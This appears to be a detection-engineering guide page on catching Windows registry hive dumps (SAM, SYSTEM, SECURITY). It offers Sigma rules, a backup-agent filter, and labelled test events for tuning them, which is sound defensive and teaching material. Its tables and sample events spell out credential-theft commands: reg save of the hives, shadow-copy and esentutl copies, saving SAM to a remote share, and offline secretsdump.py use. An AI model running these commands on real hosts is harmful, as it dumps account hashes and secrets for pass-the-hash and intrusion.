---
icon: hunt
title: Registry hive dumps
description: Catch SAM, SYSTEM and SECURITY hives saved with reg.exe or copied out of a shadow copy.
badges: ["T1003.002", "reg.exe", "shadow copies", "filters"]
attack: ["T1003.002", "T1003.004"]
---

> [!TIP] Do this
> 1. Alert on `reg save` or `reg export` of `HKLM\SAM`, `HKLM\SYSTEM` or `HKLM\SECURITY`, with either the short or the long root name, and match `reg.exe` by `OriginalFileName` too.
> 2. In the same rule, alert on any command line that names a `HarddiskVolumeShadowCopy` device and a file under `\config\`.
> 3. Exclude your backup agent by its full parent path in a [filter file](/docs/pipelines/filters).

## Three hives, two routes

The SAM hive holds the local account hashes, SECURITY holds LSA secrets and cached domain logons, and SYSTEM holds the boot key that decrypts both. With all three, an attacker runs Impacket's `secretsdump.py -sam sam.save -system system.save -security security.save LOCAL` on their own machine without touching LSASS, which matters to them because LSASS access is where most endpoint products watch hardest.

| Route | Command line |
| --- | --- |
| `reg save` | `reg save HKLM\SAM C:\Windows\Temp\sam.save` |
| Long root name | `reg.exe save HKEY_LOCAL_MACHINE\SECURITY sec.hiv` |
| Shadow copy | `copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy3\Windows\System32\config\SAM C:\Users\Public\s` |

The hive files are locked while Windows runs, so a plain `copy C:\Windows\System32\config\SAM` fails, and the operator either asks the registry to write a copy or reads the file from a snapshot. The snapshot route is the same one used against `ntds.dit`, covered on the [NTDS.dit extraction](/docs/deeper/ntds) page.

## Common rule failures

If you're writing this rule for the first time, you'll probably copy one command from a report and key on the SAM hive, since that is the one everybody has heard of.

```sigma live targets="splunk,esql@ecs_windows,kusto@microsoft_xdr" focus="6-9"
title: SAM hive saved with reg.exe
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\reg.exe'
    CommandLine|contains: 'save hklm\sam'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker saves the SAM hive to the Windows temp folder", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg save HKLM\\SAM C:\\Windows\\Temp\\sam.save"},
  {"_expect": true, "_note": "The same attacker saves the SYSTEM hive for the boot key", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg save HKLM\\SYSTEM C:\\Windows\\Temp\\system.save"},
  {"_expect": true, "_note": "An attacker uses the long root name and quotes for the SECURITY hive", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg.exe save \"HKEY_LOCAL_MACHINE\\SECURITY\" C:\\Users\\Public\\sec.hiv /y"},
  {"_expect": true, "_note": "An attacker runs a renamed copy of reg.exe from ProgramData", "Image": "C:\\ProgramData\\svc.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "svc.exe save HKLM\\SAM C:\\ProgramData\\s.dat"},
  {"_expect": true, "_note": "An attacker copies the SAM file out of a shadow copy", "Image": "C:\\Windows\\System32\\cmd.exe", "OriginalFileName": "Cmd.Exe", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "cmd.exe /c copy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy3\\Windows\\System32\\config\\SAM C:\\Users\\Public\\s"},
  {"_expect": false, "_note": "An admin reads a service's start type", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg query HKLM\\SYSTEM\\CurrentControlSet\\Services\\Spooler /v Start"},
  {"_expect": false, "_note": "A packaging script saves an application's settings key", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg save HKLM\\SOFTWARE\\Contoso\\Viewer C:\\Build\\viewer.hiv"}
]
```

One of five dumps alerts. Before reading on, try to catch the SYSTEM and SECURITY saves, the long root name, the renamed binary and the shadow copy, while the query and the application key stay quiet.

## How to fix it

The fix follows SigmaHQ's [Dumping of Sensitive Hives Via Reg.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_reg_dumping_sensitive_hives.yml) and [Sensitive File Access Via Volume Shadow Copy Backup](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_sensitive_file_access_shadowcopy.yml). It splits the binary, the verb and the hive into separate selections, so the order of words and the root's spelling stop mattering. Matching `OriginalFileName` catches the renamed copy, because Windows reads that name from the file's version resource and renaming the file does not change it.

The hive values end without a trailing backslash on purpose, so `HKLM\SAM` matches whether it is followed by a space, a quote or the end of the line. The cost is that saving a subkey such as `HKLM\SYSTEM\CurrentControlSet` also alerts. SigmaHQ avoids that with a regular expression, and the extra alert is acceptable, because saving a SYSTEM subkey to disk is rare in a normal week.

```sigma live targets="splunk,esql@ecs_windows,kusto@microsoft_xdr" focus="7-34"
title: Sensitive registry hive dumped
id: 0c7a5e21-9d4b-4f3e-8a61-2b5f7c9d1e84
logsource:
  product: windows
  category: process_creation
detection:
  selection_reg_img:
    - Image|endswith: '\reg.exe'
    - OriginalFileName: 'reg.exe'
  selection_reg_verb:
    CommandLine|contains:
      - ' save '
      - ' export '
  selection_reg_hive:
    CommandLine|contains:
      - 'hklm\sam'
      - 'hklm\system'
      - 'hklm\security'
      - 'hkey_local_machine\sam'
      - 'hkey_local_machine\system'
      - 'hkey_local_machine\security'
  selection_vss_device:
    CommandLine|contains: 'GLOBALROOT\Device\HarddiskVolumeShadowCopy'
  selection_vss_file:
    CommandLine|contains:
      - '\config\SAM'
      - '\config\SYSTEM'
      - '\config\SECURITY'
  selection_esent_img:
    - Image|endswith: '\esentutl.exe'
    - OriginalFileName: 'esentutl.exe'
  selection_esent_cli:
    CommandLine|contains|all:
      - '/vss'
      - '\config\'
  condition: all of selection_reg_* or all of selection_vss_* or all of selection_esent_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker saves the SAM hive to the Windows temp folder", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg save HKLM\\SAM C:\\Windows\\Temp\\sam.save"},
  {"_expect": true, "_note": "The same attacker saves the SYSTEM hive for the boot key", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg save HKLM\\SYSTEM C:\\Windows\\Temp\\system.save"},
  {"_expect": true, "_note": "An attacker uses the long root name and quotes for the SECURITY hive", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg.exe save \"HKEY_LOCAL_MACHINE\\SECURITY\" C:\\Users\\Public\\sec.hiv /y"},
  {"_expect": true, "_note": "An attacker runs a renamed copy of reg.exe from ProgramData", "Image": "C:\\ProgramData\\svc.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "svc.exe save HKLM\\SAM C:\\ProgramData\\s.dat"},
  {"_expect": true, "_note": "An attacker copies the SAM file out of a shadow copy", "Image": "C:\\Windows\\System32\\cmd.exe", "OriginalFileName": "Cmd.Exe", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "cmd.exe /c copy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy3\\Windows\\System32\\config\\SAM C:\\Users\\Public\\s"},
  {"_expect": true, "_note": "An attacker copies the locked SAM file through a snapshot with esentutl", "Image": "C:\\Windows\\System32\\esentutl.exe", "OriginalFileName": "esentutl.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "esentutl.exe /y /vss C:\\Windows\\System32\\config\\SAM /d C:\\Users\\Public\\s.dat"},
  {"_expect": false, "_note": "An admin reads a service's start type", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg query HKLM\\SYSTEM\\CurrentControlSet\\Services\\Spooler /v Start"},
  {"_expect": false, "_note": "A packaging script saves an application's settings key", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg save HKLM\\SOFTWARE\\Contoso\\Viewer C:\\Build\\viewer.hiv"},
  {"_expect": false, "_note": "The Contoso backup agent saves the SYSTEM hive for bare-metal restore", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Program Files\\Contoso\\Backup\\cbagent.exe", "CommandLine": "reg.exe save HKLM\\SYSTEM D:\\BMR\\system.hiv /y"},
  {"_expect": true, "_note": "An attacker uses the backup agent's remote command feature to save SAM to a share", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Program Files\\Contoso\\Backup\\cbagent.exe", "CommandLine": "reg.exe save HKLM\\SAM \\\\192.0.2.50\\drop\\sam.hiv /y"}
]
```
```yaml filter focus="8-10"
title: Contoso backup agent saves hives
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 0c7a5e21-9d4b-4f3e-8a61-2b5f7c9d1e84 # Sensitive registry hive dumped
  selection:
    ParentImage: 'C:\Program Files\Contoso\Backup\cbagent.exe'
    CommandLine|endswith: ' D:\BMR\system.hiv /y'
  condition: not selection
```

The filter pins both the parent and the destination the agent writes to. A parent path alone would hide the last event, where an attacker drives the backup agent's remote command feature to save SAM to their own share. You should plan for backup products with a "run a command on this host" feature, as they're common.

## Routes the rule misses

SigmaHQ's version also lists `ˢave` and `eˣport`, written with Unicode modifier letters. Windows maps some of those characters to plain ASCII before `reg.exe` parses its arguments, so the command still runs while a rule that looks for `save` misses it. If you take the hive selections from this page, add the lookalike verbs from the SigmaHQ rule too.

Impacket's `secretsdump.py` run against a remote host does not start `reg.exe` there. It starts the Remote Registry service if it is stopped and asks it to save each hive to `..\Temp\` with a name of eight random letters and a `.tmp` extension, then reads the files back over the `ADMIN$` share. The Remote Registry service runs inside `svchost.exe`, so Sysmon event 11 records a file such as `C:\Windows\Temp\hYqXeLwB.tmp` created by `svchost.exe`, and that shape is specific enough to alert on.

```sigma live targets="splunk,esql@ecs_windows,kusto@microsoft_xdr" focus="6-9"
title: Registry hive saved to Windows Temp over Remote Registry
logsource:
  product: windows
  category: file_event
detection:
  selection:
    Image|endswith: '\svchost.exe'
    TargetFilename|re: '^C:\\Windows\\Temp\\[A-Za-z]{8}\.tmp$'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "secretsdump makes Remote Registry save the SAM hive", "EventID": 11, "Image": "C:\\Windows\\system32\\svchost.exe", "TargetFilename": "C:\\Windows\\Temp\\hYqXeLwB.tmp"},
  {"_expect": false, "_note": "Defender's signature updater writes a temp file with a longer name", "EventID": 11, "Image": "C:\\Windows\\system32\\svchost.exe", "TargetFilename": "C:\\Windows\\Temp\\MpSigStub-0412.tmp"},
  {"_expect": false, "_note": "An installer writes an eight-letter temp file", "EventID": 11, "Image": "C:\\Windows\\Temp\\setup.exe", "TargetFilename": "C:\\Windows\\Temp\\AbCdEfGh.tmp"}
]
```

The file event carries no service name, so other services hosted in `svchost.exe` that happen to write eight-letter `.tmp` names will match too. It's best to run it for a week before paging on it, and pair it with the Remote Registry service start in the System log, which turns an odd file into a clear sign of a remote dump.

## Severity

The process rule pages at high on workstations and servers alike, because a hive save outside a known backup job has no ordinary explanation, and the filter keeps the one exception narrow. The Remote Registry file rule starts at medium until a week of data shows which services, if any, share its file name shape. You should treat a hit on either as a confirmed credential dump. Reset the local administrator password on the host, and on every host that shares it if LAPS is not deployed, because the SAM hash is all [pass-the-hash](/docs/deeper/pass-the-hash) needs.

## References

- [SigmaHQ: Dumping of Sensitive Hives Via Reg.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_reg_dumping_sensitive_hives.yml)
- [SigmaHQ: Sensitive File Access Via Volume Shadow Copy Backup](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_sensitive_file_access_shadowcopy.yml)
- [SigmaHQ: Sensitive File Copy Via Esentutl](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_esentutl_sensitive_file_copy.yml)
- [Impacket: secretsdump.py](https://github.com/fortra/impacket/blob/master/examples/secretsdump.py)
- [ATT&CK T1003.002: Security Account Manager](https://attack.mitre.org/techniques/T1003/002/)
